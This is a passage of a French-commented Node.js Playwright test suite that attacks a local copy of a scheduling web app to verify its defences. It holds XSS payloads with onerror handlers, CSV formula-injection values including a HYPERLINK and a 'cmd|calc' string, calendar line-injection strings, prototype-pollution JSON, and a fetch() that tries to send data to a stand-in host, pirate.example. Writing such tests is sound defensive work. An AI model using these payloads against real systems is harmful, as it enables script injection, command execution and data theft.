#!/usr/bin/env node
/* Tests de sécurité dans un vrai navigateur (Chromium piloté par Playwright), contre le vrai serveur en HTTPS.
 *
 * Principe : un compte malveillant (planificateur, puis administrateur) glisse du code piégé dans TOUS les champs
 * texte par l'API, exactement comme le ferait un pirate qui contourne l'interface. On ouvre ensuite chaque écran
 * (ordinateur et téléphone, en administrateur et en prestataire), chaque fiche, chaque infobulle et carte de survol :
 * aucun élément piégé ne doit apparaître dans la page et aucun code ne doit s'exécuter.
 * On vérifie aussi la politique de sécurité du contenu (CSP), l'interdiction d'afficher l'appli dans un cadre,
 * les exports Excel (formules) et agenda (.ics), et la déconnexion.
 *
 * Lancement :   node tests/test_navigateur.js
 * (Playwright et Chromium doivent être installés ; au besoin : NODE_PATH=/chemin/vers/node_modules)
 * Tout se passe dans une copie temporaire de l'application : les vraies données ne sont jamais touchées.
 */
'use strict';
const { chromium } = require('playwright');
const fs = require('fs'), path = require('path'), os = require('os'), cp = require('child_process'), https = require('https'), net = require('net');

const APP = path.resolve(__dirname, '..');
const DAY = '2026-12-15', DAY2 = '2026-12-16', DAY3 = '2026-12-17';
let failed = 0, passed = 0;
const ok = (cond, msg, detail) => {
  if (cond) passed++; else failed++;
  console.log((cond ? 'OK     ' : 'ÉCHEC  ') + msg + (!cond && detail ? '\n         → ' + String(detail).slice(0, 600) : ''));
};
const sleep = ms => new Promise(r => setTimeout(r, ms));
const section = t => console.log('\n— ' + t);

/* ------------------------------------------------------------------ serveur de test */
function freePort() { return new Promise(res => { const s = net.createServer(); s.listen(0, '127.0.0.1', () => { const p = s.address().port; s.close(() => res(p)); }); }); }
async function startServer() {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'plantech-nav-'));
  const root = path.join(tmp, 'app'); fs.mkdirSync(root);
  for (const d of ['js', 'css', 'assets']) fs.cpSync(path.join(APP, d), path.join(root, d), { recursive: true });
  for (const f of ['index.html', 'mobile.html', 'manifest.webmanifest', 'sw.js', 'server.py', 'certificats.py']) fs.copyFileSync(path.join(APP, f), path.join(root, f));
  // Script d'essai servi par le serveur lui-même (donc autorisé par la CSP) : il vérifie que même un script légitime
  // ne peut pas transformer du texte en code (eval). Les essais lancés par Playwright, eux, échappent à la CSP.
  fs.writeFileSync(path.join(root, 'js', '__essai-csp.js'), "window.__cspEval = (function () { var o = {}; try { eval('1'); o.eval = 'exécuté'; } catch (e) { o.eval = e.name; } try { new Function('return 1')(); o.fn = 'exécuté'; } catch (e) { o.fn = e.name; } try { setTimeout('window.__st = 1', 0); } catch (e) { o.st = e.name; } return o; })();\n");
  const port = await freePort();
  const log = fs.openSync(path.join(tmp, 'serveur.log'), 'w');
  const proc = cp.spawn('python3', ['-B', 'server.py', '--port', String(port), '--no-browser'],
    { cwd: root, stdio: ['ignore', log, log], env: Object.assign({}, process.env, { PYTHONIOENCODING: 'utf-8' }) });
  const data = path.join(root, 'data'), pwf = path.join(data, 'mots-de-passe-initiaux.txt'), caf = path.join(data, 'tls', 'PlanTech-certificat.crt');
  let up = false;
  for (let i = 0; i < 200 && !up; i++) {
    if (fs.existsSync(pwf) && fs.existsSync(caf)) {
      up = await new Promise(res => { const c = net.connect(port, '127.0.0.1', () => { c.end(); res(true); }); c.on('error', () => res(false)); });
    }
    if (!up) await sleep(200);
  }
  if (!up) throw new Error('le serveur de test ne démarre pas (voir ' + path.join(tmp, 'serveur.log') + ')');
  const pw = {};
  for (const line of fs.readFileSync(pwf, 'utf8').split('\n')) { const m = /identifiant : (\S+)\s+mot de passe : (\S+)/.exec(line); if (m) pw[m[1]] = m[2]; }
  return { tmp, root, port, proc, pw, ca: fs.readFileSync(caf), base: `https://localhost:${port}` };
}

function api(S, method, p, body, token, raw) {
  return new Promise((res, rej) => {
    const data = raw != null ? Buffer.from(raw) : body !== undefined ? Buffer.from(JSON.stringify(body)) : null;
    const headers = {};
    if (data) { headers['Content-Type'] = 'application/json'; headers['Content-Length'] = data.length; }
    if (token) headers.Authorization = 'Bearer ' + token;
    const r = https.request({ host: 'localhost', port: S.port, path: p, method, ca: S.ca, headers }, resp => {
      let b = ''; resp.setEncoding('utf8'); resp.on('data', c => { b += c; });
      resp.on('end', () => { let j = null; try { j = JSON.parse(b); } catch (e) { /* pas du JSON */ } res({ status: resp.statusCode, json: j, text: b, headers: resp.headers }); });
    });
    r.on('error', rej); if (data) r.write(data); r.end();
  });
}
/* Connexion + remplacement du mot de passe initial (sinon l'appli impose d'abord le changement). */
async function session(S, username) {
  let r = await api(S, 'POST', '/api/login', { username, password: S.pw[username] });
  if (r.status !== 200) throw new Error(`connexion de ${username} impossible (${r.status})`);
  const np = 'Essai-Navigateur-' + username + '-2026!';
  r = await api(S, 'POST', '/api/password', { old: S.pw[username], new: np }, r.json.token);
  if (r.status !== 200) throw new Error(`changement du mot de passe de ${username} impossible (${r.status} ${r.text})`);
  return { token: r.json.token, user: r.json.user };
}
async function ops(S, tok, list, log) {
  const r = await api(S, 'POST', '/api/ops', { ops: list, log: log || { kind: 'edit', text: 'essai' } }, tok);
  return r;
}

/* ------------------------------------------------------------------ charges piégées */
// Chaque charge porte une étiquette (data-xss=…) : si on la retrouve comme élément dans la page, c'est une injection.
// Elle tente aussi de sortir d'un attribut ("'), d'une zone de texte (</textarea>) et d'exécuter du code (onerror).
const X = tag => `"'></textarea><img src=x data-xss=${tag} onerror=__xss=1>`;
const XS = tag => `"'><img src=x data-xss=${tag} onerror=__xss=1>`; // version courte (champs limités à 60 caractères)

async function inject(S, admin, planif, st) {
  const s = JSON.parse(JSON.stringify(st.settings));
  const type0 = s.types[0].code, dtype0 = (s.decoTypes[0] || {}).code, status0 = s.defaultStatus || s.statuses[0].code;
  const slots = s.slots;
  // --- par l'administrateur : réglages, techniciens, comptes
  s.appName = XS('an'); s.company = XS('co');
  s.types[0].label = X('ty'); s.statuses[0].label = X('st');
  if (s.decoTypes[0]) s.decoTypes[0].label = X('dt');
  if (s.vcodes && s.vcodes[0]) s.vcodes[0].label = X('vc');
  s.blockReasons = (s.blockReasons || []).concat([X('br')]);
  s.teams = (s.teams || []).concat([XS('tm')]);
  s.communes = (s.communes || []).concat([X('cm')]);
  s.mainCommunes = (s.mainCommunes || []).concat([{ name: X('mc'), letter: XS('ml') }]);
  s.holidays = Object.assign({}, s.holidays, { custom: [{ date: '2026-12-18', name: X('hn'), icon: XS('hi') }] });
  if (s.weather) s.weather.city = X('wc');
  let r = await ops(S, admin.token, [{ op: 'set', col: 'settings', item: s }]);
  // Champs « techniques » : le serveur refuse le texte piégé (voulu). On le remplace et on garde le reste des pièges.
  const fixes = { icon: ['pictogramme de jour férié', () => { s.holidays.custom[0].icon = '📌'; }],
    letter: ['lettre de commune', () => { s.mainCommunes[s.mainCommunes.length - 1].letter = 'Z'; }] };
  for (let i = 0; i < 4 && r.status === 400; i++) {
    const k = Object.keys(fixes).find(f => r.text.includes('« ' + f + ' »'));
    if (!k) break;
    ok(true, fixes[k][0] + ' piégé : refusé par le serveur');
    fixes[k][1](); delete fixes[k];
    r = await ops(S, admin.token, [{ op: 'set', col: 'settings', item: s }]);
  }
  ok(r.status === 200, 'préparation : réglages piégés enregistrés par l\'administrateur', r.text);
  const jose = st.technicians.find(t => t.id === 't_jose');
  r = await ops(S, admin.token, [
    { op: 'put', col: 'technicians', item: Object.assign({}, jose, { name: XS('tn'), company: X('tc') }) },
    { op: 'put', col: 'technicians', item: { id: 't_x1', name: X('tn2'), team: s.teams[0], color: '#123456', external: false, active: true, order: 99 } }
  ]);
  ok(r.status === 200, 'préparation : techniciens piégés', r.text);
  const uAnt = st.users.find(u => u.username === 'antonin');
  r = await api(S, 'PUT', '/api/users/' + uAnt.id, { name: XS('un') }, admin.token);
  ok(r.status === 200, 'préparation : nom de compte piégé (apparaît dans « connecté », l\'historique, « modifié par »)', r.text);

  // --- par le planificateur : tout ce qu'il a le droit d'écrire
  const base = { status: status0, type: type0, span: 1, v: '' };
  const items = [
    Object.assign({}, base, { id: 'i_x1', techIds: ['t_jose', 't_armin'], date: DAY, time: slots[0], urgent: true, name: X('in'), address: X('ia'), commune: X('ic'), phone: X('ip'), ref: X('ir'), notes: X('io'), updatedBy: X('iu'), createdBy: X('ib'), updatedAt: X('ud') }),
    Object.assign({}, base, { id: 'i_x2', techIds: ['t_jose'], date: DAY2, time: slots[1], name: X('in2'), address: X('ia2'), commune: X('mc'), notes: X('io2') }),
    Object.assign({}, base, { id: 'i_x3', techIds: ['t_armin', 't_x1'], date: DAY2, time: slots[2], name: X('in3'), address: X('ia3'), commune: X('ic3') })
  ];
  r = await ops(S, planif.token, items.map(it => ({ op: 'put', col: 'interventions', item: it })), { kind: 'create', text: X('lt'), ref: { col: 'interventions', id: XS('lr1'), date: XS('lr2') } });
  ok(r.status === 200, 'préparation : rendez-vous piégés enregistrés par un planificateur', r.text);
  r = await ops(S, planif.token, [
    { op: 'put', col: 'decos', item: { id: 'd_x1', techId: 't_jose', date: DAY, v: '', name: X('dn'), address: X('da'), commune: X('dc'), notes: X('do'), type: dtype0, status: status0, order: 0 } },
    { op: 'put', col: 'decos', item: { id: 'd_x2', techId: 't_armin', date: DAY, v: '', name: X('dn2'), address: X('da2'), commune: X('dc2'), type: dtype0, status: status0, order: 0 } },
    { op: 'put', col: 'blocks', item: { id: 'b_x1', techId: 't_jose', date: DAY3, period: 'am', reason: X('bk'), note: X('bn') } },
    { op: 'put', col: 'blocks', item: { id: 'b_x2', techId: 't_armin', date: DAY3, period: 'pm', reason: X('bk2'), note: X('bn2') } },
    { op: 'put', col: 'memos', item: { id: 'm_x1', text: X('mt'), author: X('ma'), updatedBy: X('mu'), createdAt: new Date().toISOString(), pinned: true } },
    { op: 'put', col: 'extraSlots', item: { id: 'x_x1', techIds: ['t_jose', 't_armin'], date: DAY2, time: '18:30', label: X('xl') } }
  ], { kind: X('lk'), text: X('lt2') });
  ok(r.status === 200, 'préparation : déco/reco, absences, mémo et créneau spécial piégés', r.text);
  // pollution de prototype : clés « __proto__ » / « constructor » envoyées telles quelles (JSON brut)
  const raw = `{"ops":[{"op":"put","col":"interventions","item":{"id":"i_proto","__proto__":{"polluted":"oui"},"constructor":{"prototype":{"polluted2":"oui"}},"techIds":["t_jose"],"date":"${DAY}","time":"${slots[3] || slots[1]}","span":1,"v":"","name":"proto","type":"${type0}","status":"${status0}"}}],"log":{"kind":"edit","text":"proto","__proto__":{"polluted3":"oui"}}}`;
  r = await api(S, 'POST', '/api/ops', undefined, planif.token, raw);
  ok(r.status === 200 || r.status === 400, 'préparation : élément avec « __proto__ » envoyé (accepté ou refusé, sans planter)', r.status + ' ' + r.text);
  // jeux pour les exports
  r = await ops(S, planif.token, [
    { op: 'put', col: 'interventions', item: Object.assign({}, base, { id: 'i_csv', techIds: ['t_jose'], date: DAY3, time: slots[slots.length - 1], name: '=HYPERLINK("https://pirate.example/?x="&A1;"Cliquez")', address: '+cmd|\' /C calc\'!A0', commune: '@SUM(1+1)*cmd', phone: '+33 6 12 34 56 78', ref: '\t=1+1', notes: '-2+3+cmd|calc' }) },
    { op: 'put', col: 'interventions', item: Object.assign({}, base, { id: 'i_ics', techIds: ['t_jose'], date: DAY2, time: slots[slots.length - 1], name: 'Client\rATTENDEE:mailto:pirate@example.com', address: 'Rue\r\nX-INJECTE:1', commune: 'Ville\nBEGIN:VALARM', notes: 'Note\r\rEND:VEVENT\r\nBEGIN:VEVENT\r\nSUMMARY:Faux' }) }
  ]);
  ok(r.status === 200, 'préparation : rendez-vous pour les essais d\'export (formules Excel, retours à la ligne .ics)', r.text);
  return { uAnt };
}

/* ------------------------------------------------------------------ inspection d'une page */
const SCAN = () => {
  const tags = s => s.map(e => e.getAttribute('data-xss'));
  const found = tags([...document.querySelectorAll('[data-xss]')]);
  const parse = html => { const t = document.createElement('template'); t.innerHTML = html; return tags([...t.content.querySelectorAll('[data-xss]')]); };
  // Ce que chaque infobulle et chaque carte de survol afficherait (même code que l'appli, sans exécuter quoi que ce soit)
  // (U.tipHtml : ce que l'infobulle de l'appli fait du texte ; sans lui, l'ancienne insertion brute)
  const tipHtml = window.U && window.U.tipHtml ? window.U.tipHtml : (x => x);
  const tips = []; document.querySelectorAll('[data-tip]').forEach(el => tips.push(...parse(tipHtml(el.dataset.tip))));
  const hcs = [];
  if (window.Views && window.Views.hoverHtml) document.querySelectorAll('[data-hc]').forEach(el => hcs.push(...parse(window.Views.hoverHtml(el.dataset.hc, el.dataset.kind) || '')));
  const shown = [...new Set((document.body.innerText.match(/data-xss=([a-z0-9]+)/g) || []).map(x => x.slice(9)))];
  const P = Object.prototype;
  return { found, tips, hcs, shown, xss: window.__xss, csp: (window.__csp || []).splice(0), proto: P.polluted || P.polluted2 || P.polluted3 || null };
};

async function main() {
  const S = await startServer();
  let browser;
  const allShown = new Set(), probs = [];
  try {
    section('Préparation : comptes et données piégées');
    const admin = await session(S, 'armin'), planif = await session(S, 'antonin'), presta = await session(S, 'jose');
    const st = (await api(S, 'GET', '/api/state', undefined, admin.token)).json;
    const { uAnt } = await inject(S, admin, planif, st);
    // le planificateur piégé reste connecté en direct : son nom apparaît dans « connecté(e) »
    const sse = https.get({ host: 'localhost', port: S.port, path: '/api/events?token=' + encodeURIComponent(planif.token), ca: S.ca }, res => res.resume());
    sse.on('error', () => {});

    browser = await chromium.launch();
    const newPage = async (tok, viewport, extra) => {
      const ctx = await browser.newContext(Object.assign({ ignoreHTTPSErrors: true, viewport, acceptDownloads: true }, extra || {}));
      await ctx.addInitScript(t => {
        try { if (!sessionStorage.getItem('__essai')) { sessionStorage.setItem('__essai', '1'); localStorage.setItem('plantech.session', JSON.stringify({ token: t })); } } catch (e) { /* page d'erreur d'un cadre bloqué */ }
        window.__csp = [];
        document.addEventListener('securitypolicyviolation', e => {
          const t = e.target, where = t && t.outerHTML ? t.outerHTML.slice(0, 140) + (t.isConnected ? '' : ' (hors page)') : (t && t.nodeName) || '';
          window.__csp.push(e.violatedDirective + ' ' + (e.blockedURI || '') + ' ' + (e.sample || '') + ' @ ' + where);
        }, true);
      }, tok);
      const p = await ctx.newPage();
      p.__dialogs = []; p.__errors = []; p.__reqs = [];
      p.on('dialog', d => { p.__dialogs.push(d.message()); d.dismiss().catch(() => {}); });
      p.on('pageerror', e => p.__errors.push(e.message));
      p.on('request', q => p.__reqs.push(q.url()));
      return p;
    };
    const check = async (p, where) => {
      const r = await p.evaluate(SCAN);
      r.shown.forEach(x => allShown.add(x));
      const bad = [];
      if (r.found.length) bad.push('éléments injectés dans la page : ' + r.found.join(', '));
      if (r.tips.length) bad.push('infobulle qui interprète du HTML : ' + [...new Set(r.tips)].join(', '));
      if (r.hcs.length) bad.push('carte de survol : ' + [...new Set(r.hcs)].join(', '));
      if (r.xss !== undefined) bad.push('CODE EXÉCUTÉ (window.__xss)');
      if (r.csp.length) bad.push('violations CSP (tentatives bloquées) : ' + r.csp.slice(0, 3).join(' | '));
      if (r.proto) bad.push('prototype JavaScript pollué');
      if (p.__dialogs.length) bad.push('boîte de dialogue ouverte : ' + p.__dialogs.splice(0).join(' | '));
      ok(!bad.length, where, bad.join(' ; '));
      if (bad.length) probs.push(where + ' : ' + bad.join(' ; '));
      return r;
    };
    const hoverReal = async (p, where) => { // survol réel des éléments dont l'infobulle contient du texte piégé
      const n = await p.evaluate(() => { const els = [...document.querySelectorAll('[data-tip]')].filter(e => /data-xss/.test(e.dataset.tip) && e.offsetParent); els.slice(0, 6).forEach((e, i) => e.setAttribute('data-hv', i)); return Math.min(6, els.length); });
      const hit = [];
      for (let i = 0; i < n; i++) {
        await p.evaluate(i => { const e = document.querySelector(`[data-hv="${i}"]`); if (e) e.dispatchEvent(new MouseEvent('mouseover', { bubbles: true })); }, i);
        await sleep(380);
        const f = await p.evaluate(() => [...document.querySelectorAll('.tip [data-xss], .hovercard [data-xss]')].map(e => e.getAttribute('data-xss')));
        hit.push(...f);
        await p.evaluate(i => { const e = document.querySelector(`[data-hv="${i}"]`); if (e) e.dispatchEvent(new MouseEvent('mouseout', { bubbles: true })); }, i);
      }
      if (n) ok(!hit.length, `${where} : survol réel de ${n} infobulle(s) contenant du texte piégé`, 'injecté : ' + [...new Set(hit)].join(', '));
      await p.evaluate(() => (window.__csp || []).splice(0));
    };

    /* ---------------------------------------------------------- ordinateur, administrateur */
    section('Ordinateur — administrateur : tous les écrans');
    const p = await newPage(admin.token, { width: 1600, height: 1000 });
    const main = await p.goto(S.base + '/index.html');
    await p.waitForSelector('#vtabs', { timeout: 15000 }); await sleep(1200);
    ok(await p.evaluate(() => Store.mode === 'server' && Store.user && Store.user.username === 'armin'), 'connecté en mode serveur (temps réel)');
    await check(p, 'chargement de l\'application');
    const ic = await p.evaluate(x => H.safeIcon ? H.safeIcon(x) : null, XS('hi'));
    ok(ic !== null && !/[<>"'&]/.test(ic), 'pictogramme de jour férié piégé (ancienne base) neutralisé dans le navigateur', ic);
    for (const v of ['accueil', 'planning', 'jour', 'edt', 'mois', 'stats', 'historique']) {
      await p.evaluate(([v, d]) => { UI.closeAll(); App.go(v, d, v === 'edt' ? { tech: 't_jose' } : undefined); }, [v, DAY]);
      await sleep(700);
      await check(p, `vue « ${v} »`);
      await hoverReal(p, `vue « ${v} »`);
    }
    for (const tab of ['techniciens', 'comptes', 'types', 'statuts', 'creneaux', 'feries', 'donnees']) {
      await p.evaluate(tab => { UI.closeAll(); App.adminTab = tab; App.go('admin'); App.render({ anim: 'view' }); }, tab);
      await sleep(500);
      await check(p, `administration, onglet « ${tab} »`);
    }
    section('Ordinateur — fiches, recherche, notifications');
    const openers = {
      'fiche rendez-vous': () => Forms.item({ id: 'i_x1' }), 'fiche rendez-vous (duo)': () => Forms.item({ id: 'i_x3' }),
      'fiche déco/reco': () => Forms.deco({ id: 'd_x1' }), 'fiche absence': () => Forms.block({ id: 'b_x1' }),
      'fiche créneau spécial': () => Forms.xslot({ id: 'x_x1' }), 'fiche technicien': () => Views.techForm('t_jose'),
      'nouveau rendez-vous (listes déroulantes)': () => Forms.item({ date: '2026-12-15', techId: 't_jose' }),
      'nouvelle absence (motifs)': () => Forms.block({ techId: 't_jose', date: '2026-12-18' }),
      'fiche compte': null, 'recherche': () => Views.openSearch(), 'aide': () => Views.openHelp()
    };
    for (const [name, fn] of Object.entries(openers)) {
      if (name === 'fiche compte') { await p.evaluate(id => { UI.closeAll(); Views.userForm(id); }, uAnt.id); }
      else { await p.evaluate(fn); }
      await sleep(450);
      if (name === 'recherche') { await p.keyboard.type('xss'); await sleep(500); }
      await check(p, name);
      await p.evaluate(() => UI.closeAll());
    }
    await p.evaluate(() => App.go('planning', '2026-12-15'));
    // notification en direct : un autre compte enregistre pendant que l'administrateur regarde
    await ops(S, planif.token, [{ op: 'put', col: 'memos', item: { id: 'm_x2', text: X('mt2'), author: X('ma2'), createdAt: new Date().toISOString() } }], { kind: 'create', text: X('rt') });
    await sleep(700);
    await check(p, 'notification en direct (modification faite par un autre compte)');

    section('Ordinateur — politique de sécurité du contenu (CSP)');
    const h = main.headers();
    const csp = h['content-security-policy'] || '';
    ok(/default-src 'self'/.test(csp) && /script-src 'self'(;|$)/.test(csp.replace(/ +;/g, ';')) && !/script-src[^;]*unsafe/.test(csp), 'CSP : scripts uniquement depuis le serveur, ni « unsafe-inline » ni « unsafe-eval »', csp);
    ok(/object-src 'none'/.test(csp) && /base-uri 'self'|base-uri 'none'/.test(csp) && /frame-ancestors 'none'/.test(csp) && /form-action 'self'/.test(csp), 'CSP : pas de plugins, base d\'URL et formulaires verrouillés, pas d\'affichage dans un cadre', csp);
    ok(h['x-frame-options'] === 'DENY' && h['x-content-type-options'] === 'nosniff' && /no-referrer|same-origin|strict-origin/.test(h['referrer-policy'] || ''), 'en-têtes : X-Frame-Options DENY, nosniff, Referrer-Policy', JSON.stringify(h));
    const cspT = await p.evaluate(async () => {
      const out = {};
      await new Promise(r => { const s0 = document.createElement('script'); s0.src = 'js/__essai-csp.js'; s0.onload = r; s0.onerror = r; document.body.appendChild(s0); });
      Object.assign(out, window.__cspEval || { eval: 'script d\'essai non chargé' });
      const d = document.createElement('div'); d.innerHTML = '<img src="x" onerror="window.__inl=1"><a href="javascript:window.__js=1" id="__jl">x</a>'; document.body.appendChild(d);
      const s = document.createElement('script'); s.textContent = 'window.__sc=1'; document.body.appendChild(s);
      const e = document.createElement('script'); e.src = 'https://cdn.pirate.example/x.js'; document.body.appendChild(e);
      document.getElementById('__jl').click();
      const f = document.createElement('iframe'); f.src = 'https://pirate.example/'; document.body.appendChild(f);
      let conn = 'bloqué'; try { await fetch('https://pirate.example/vol?d=1', { mode: 'no-cors' }); conn = 'parti'; } catch (er) { conn = 'bloqué'; }
      await new Promise(r => setTimeout(r, 500));
      out.inline = !!window.__inl; out.script = !!window.__sc; out.js = !!window.__js; out.st = !!window.__st; out.conn = conn;
      out.v = (window.__csp || []).splice(0).map(x => x.split(' ')[0]);
      d.remove(); f.remove();
      return out;
    });
    ok(cspT.eval === 'EvalError' && cspT.fn === 'EvalError' && !cspT.st, 'CSP : eval(), new Function() et setTimeout(texte) refusés', JSON.stringify(cspT));
    ok(!cspT.inline && !cspT.script && !cspT.js, 'CSP : attribut onerror, <script> glissé dans la page et lien javascript: ne s\'exécutent pas', JSON.stringify(cspT));
    ok(cspT.conn === 'bloqué' && cspT.v.some(v => /script-src/.test(v)) && cspT.v.some(v => /connect-src/.test(v)) && cspT.v.some(v => /frame-src|child-src|default-src/.test(v)), 'CSP : script externe, cadre externe et envoi de données vers un autre site bloqués', JSON.stringify(cspT));
    // affichage dans un cadre par un site tiers (« clickjacking »)
    const pf = await newPage(admin.token, { width: 900, height: 700 });
    await pf.route('https://site-tiers.example/**', r => r.fulfill({ contentType: 'text/html', body: `<iframe id=f src="${S.base}/index.html" width=800 height=600></iframe>` }));
    await pf.goto('https://site-tiers.example/');
    await sleep(1500);
    const framed = await pf.evaluate(() => { try { const d = document.getElementById('f').contentDocument; return d && d.querySelector('#vtabs') ? 'affiché' : 'vide'; } catch (e) { return 'bloqué'; } });
    const fr = pf.frames().find(f => f.url().includes(':' + S.port));
    const inside = fr ? await fr.evaluate(() => !!document.querySelector('#vtabs, #login, .login')).catch(() => false) : false;
    ok(!inside, 'un site tiers ne peut pas afficher l\'application dans un cadre (« clickjacking »)', framed);
    await pf.context().close();

    section('Ordinateur — exports');
    const exp = await p.evaluate(async ([d1, d3]) => {
      const got = []; const orig = U.download; U.download = (name, content) => got.push({ name, content: String(content) });
      App.go('planning', d1); App.exportCsv(U.monday(d1), U.addDays(U.monday(d1), 6));
      App.go('stats', d1); try { Views.statsCsv(); } catch (e) { got.push({ name: 'stats-erreur', content: e.message }); }
      App.go('planning', d1); App.exportIcs('t_jose');
      U.download = orig; return got;
    }, [DAY, DAY3]);
    const csv = (exp.find(e => /\.csv$/.test(e.name) && /^planning_/.test(e.name)) || {}).content || '';
    const scsv = (exp.find(e => /\.csv$/.test(e.name) && !/^planning_/.test(e.name)) || {}).content || '';
    const ics = (exp.find(e => /\.ics$/.test(e.name)) || {}).content || '';
    const cells = t => { const out = []; let c = '', q = false; for (let i = 0; i < t.length; i++) { const ch = t[i]; if (q) { if (ch === '"') { if (t[i + 1] === '"') { c += '"'; i++; } else q = false; } else c += ch; } else if (ch === '"') q = true; else if (ch === ';' || ch === '\n') { out.push(c.replace(/\r$/, '')); c = ''; } else c += ch; } out.push(c); return out.map(x => x.replace(/^﻿/, '')); };
    const dangerous = t => cells(t).filter(c => /^[=+\-@\t\r]/.test(c) && !/^[+-]?[\d\s.,()/:]+$/.test(c));
    ok(csv.includes('HYPERLINK') && !dangerous(csv).length, 'export Excel (CSV) du planning : aucune cellule ne commence par une formule (=, +, -, @)', 'cellules dangereuses : ' + JSON.stringify(dangerous(csv).slice(0, 5)));
    ok(csv.includes('+33 6 12 34 56 78') && !csv.includes("'+33 6"), 'export Excel : les numéros de téléphone restent intacts', '');
    ok(scsv.length > 0 && !dangerous(scsv).length, 'export Excel des statistiques : aucune formule', JSON.stringify(dangerous(scsv).slice(0, 5)) + (scsv ? '' : ' (export vide)'));
    const icsLines = ics.split('\r\n');
    const badIcs = icsLines.filter(l => /^(ATTENDEE|X-INJECTE|BEGIN:VALARM|SUMMARY:Faux)/.test(l) || /[\r\n]/.test(l));
    ok(ics.includes('BEGIN:VCALENDAR') && ics.includes('pirate@example.com') && !badIcs.length, 'export agenda (.ics) : un retour à la ligne caché ne peut pas ajouter de champ (invité, alarme, faux rendez-vous)', JSON.stringify(badIcs.slice(0, 4)));

    section('Ordinateur — réseau et session');
    const foreign = [...new Set(p.__reqs.filter(u => !u.startsWith(S.base) && !/^(data|blob):/.test(u) && !u.startsWith('https://api.open-meteo.com/') && !/pirate\.example/.test(u)).map(u => u.split('?')[0]))];
    ok(!foreign.length, 'l\'application ne contacte aucun autre site (hors météo Open-Meteo)', foreign.join(', '));
    const met = p.__reqs.filter(u => u.startsWith('https://api.open-meteo.com/'));
    ok(met.every(u => !/[<>"']|%3C|data-xss/i.test(u)), 'la ville météo piégée ne passe pas dans l\'adresse de la météo', met[0]);
    ok(await p.evaluate(() => document.cookie === ''), 'aucun cookie : la session n\'est pas envoyée automatiquement (protection CSRF)');
    ok(!p.__errors.length, 'aucune erreur JavaScript pendant tous ces essais', p.__errors.slice(0, 3).join(' | '));
    const lo = await p.evaluate(() => { App.logout(); return { ls: localStorage.getItem('plantech.session'), ss: sessionStorage.getItem('plantech.session'), tok: Store.token, user: !!Store.user, db: !!(Store.db && Store.db.interventions && Store.db.interventions.length) }; });
    await sleep(400);
    ok(!lo.ls && !lo.ss && !lo.tok && !lo.user, 'déconnexion : jeton effacé du navigateur', JSON.stringify(lo));
    const after = await p.evaluate(() => ({ login: !document.querySelector('#login').hidden && !!document.querySelector('#login input[type=password]'),
      app: document.querySelector('#app').hidden, items: document.querySelectorAll('#view .it, #view .deco-row').length, mem: Store.db.interventions.length }));
    ok(after.login && after.app && !after.items && !after.mem, 'déconnexion : écran de connexion ; le planning ne reste ni dans la page ni en mémoire', JSON.stringify(after));
    await check(p, 'écran de connexion (nom et société piégés)');
    await p.fill('#login input[name=u]', 'armin'); await p.fill('#login input[name=p]', 'Essai-Navigateur-armin-2026!');
    await p.press('#login input[name=p]', 'Enter');
    await p.waitForFunction(() => Store.user && !document.querySelector('#app').hidden && Store.db.interventions.length > 0, null, { timeout: 15000 }).catch(() => {});
    ok(await p.evaluate(() => !!Store.user && Store.db.interventions.length > 0), 'reconnexion : le planning est rechargé depuis le serveur');
    await check(p, 'après reconnexion');
    await p.context().close();

    /* ---------------------------------------------------------- ordinateur, prestataire */
    section('Ordinateur — prestataire (lecture seule)');
    const pp = await newPage(presta.token, { width: 1500, height: 950 });
    await pp.goto(S.base + '/index.html'); await pp.waitForSelector('#vtabs', { timeout: 15000 }); await sleep(1000);
    const views = await pp.evaluate(() => App.views());
    ok(!views.includes('admin') && !views.includes('historique'), 'prestataire : pas d\'administration ni d\'historique', views.join(', '));
    for (const v of views) { await pp.evaluate(([v, d]) => App.go(v, d), [v, DAY]); await sleep(600); await check(pp, `prestataire, vue « ${v} »`); }
    const leak = await pp.evaluate(() => {
      const ext = new Set(Store.db.technicians.filter(t => t.external).map(t => t.id));
      return { users: (Store.db.users || []).map(u => u.username), logs: (Store.db.log || []).length,
        internes: Store.db.interventions.filter(i => !i.techIds.some(t => ext.has(t))).length };
    });
    ok(leak.users.join() === 'jose' && leak.logs === 0, 'prestataire : seul son propre compte et aucun historique dans le navigateur', JSON.stringify(leak));
    ok(leak.internes === 0, 'prestataire : aucun rendez-vous des techniciens internes dans le navigateur', JSON.stringify(leak));
    await pp.context().close();

    /* ---------------------------------------------------------- téléphone */
    for (const [who, tok] of [['administrateur', admin.token], ['prestataire', presta.token]]) {
      section(`Téléphone — ${who}`);
      const m = await newPage(tok, { width: 390, height: 844 }, { isMobile: true, hasTouch: true, deviceScaleFactor: 1 });
      await m.goto(S.base + '/mobile.html'); await m.waitForSelector('[data-tab]', { timeout: 15000 }); await sleep(1200);
      await check(m, `téléphone (${who}) : ouverture`);
      for (const tab of ['jour', 'semaine', 'chercher', 'plus']) {
        await m.click(`[data-tab="${tab}"]`); await sleep(500);
        if (tab === 'chercher') { await m.fill('#m-q', 'xss'); await m.dispatchEvent('#m-q', 'input'); await sleep(500); }
        await check(m, `téléphone (${who}) : onglet « ${tab} »`);
      }
      await m.click('[data-tab="jour"]'); await sleep(400);
      const opens = await m.evaluate(() => [...document.querySelectorAll('[data-open]')].map(e => e.dataset.open).filter((v, i, a) => a.indexOf(v) === i).slice(0, 6));
      for (const o of opens) {
        await m.evaluate(o => document.querySelector(`[data-open="${o}"]`).click(), o); await sleep(450);
        await check(m, `téléphone (${who}) : fiche ${o}`);
        await m.evaluate(() => { const c = document.querySelector('.sheet [data-close], [data-close]'); if (c) c.click(); }); await sleep(300);
      }
      // notification d'un nouveau rendez-vous arrivé en direct
      await ops(S, planif.token, [{ op: 'put', col: 'interventions', item: { id: 'i_live_' + who.slice(0, 3), techIds: ['t_jose', 't_armin'], date: DAY, time: st.settings.slots[4] || st.settings.slots[2], span: 1, v: '', type: st.settings.types[0].code, status: st.settings.defaultStatus || st.settings.statuses[0].code, name: X('nl'), address: X('nla') } }], { kind: 'create', text: X('rt2') });
      await sleep(900);
      await check(m, `téléphone (${who}) : notification « nouveau rendez-vous » en direct`);
      ok(!m.__errors.length, `téléphone (${who}) : aucune erreur JavaScript`, m.__errors.slice(0, 3).join(' | '));
      // déconnexion : la copie hors connexion (planning + jeton) est effacée du téléphone
      const had = await m.evaluate(() => !!localStorage.getItem('plantech.m.cache'));
      await m.keyboard.press('Escape'); await sleep(200);
